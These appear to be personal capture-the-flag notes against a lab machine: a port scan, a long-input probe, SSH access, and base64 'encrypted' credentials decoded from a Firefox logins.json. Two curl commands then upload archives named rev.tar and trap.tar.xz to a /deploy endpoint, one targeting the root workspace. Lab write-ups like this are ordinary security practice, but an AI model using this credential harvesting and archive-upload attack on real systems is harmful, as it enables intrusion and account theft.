# NOTES

Machine IP = 10.129.203.190

Open Ports

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.6 (protocol 2.0)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
| http-auth: 
| HTTP/1.1 401 UNAUTHORIZED\x0D
|_  Basic realm=Zentara
|_http-server-header: nginx/1.24.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel


python3 -c "print( 'A' * 300 )"
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA

ssh alpine@10.129.203.190

7f906e0ee8ec:~/.mozilla/firefox/zentara.default$ 

{"nextId":2,"logins":[{"id":1,"hostname":"http://172.17.0.1","httpRealm":"Zentara","formActionOrigin":null,"usernameField":"","passwordField":"","encryptedUsername":"Ym9i","encryptedPassword":"Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==","guid":"{a1b2c3d4-e5f6-7890-abcd-ef1234567890}","encType":0,"timeCreated":1730000000000,"timeLastUsed":1730900000000,"timePasswordChanged":1730000000000,"timesUsed":14}],"potentiallyVulnerablePasswords":[],"dismissedBreachAlertsByLoginGUID":{},"version":3}



encrypted passwd is base64
bob
CorrectHorseBatteryStaple


388ee823df1a2b169e7766d206e48865




curl -X POST http://10.129.203.190/deploy -H 'Authorization: Basic Ym9iOkNvcnJlY3RIb3JzZUJhdHRlcnlTdGFwbGU=' -F 'archive=@rev.tar' -F 'workspace=/'

curl -X POST http://10.129.203.190/deploy -H 'Authorization: Basic Ym9iOkNvcnJlY3RIb3JzZUJhdHRlcnlTdGFwbGU=' -F 'archive=@trap.tar.xz' -F 'workspace=/workspace'
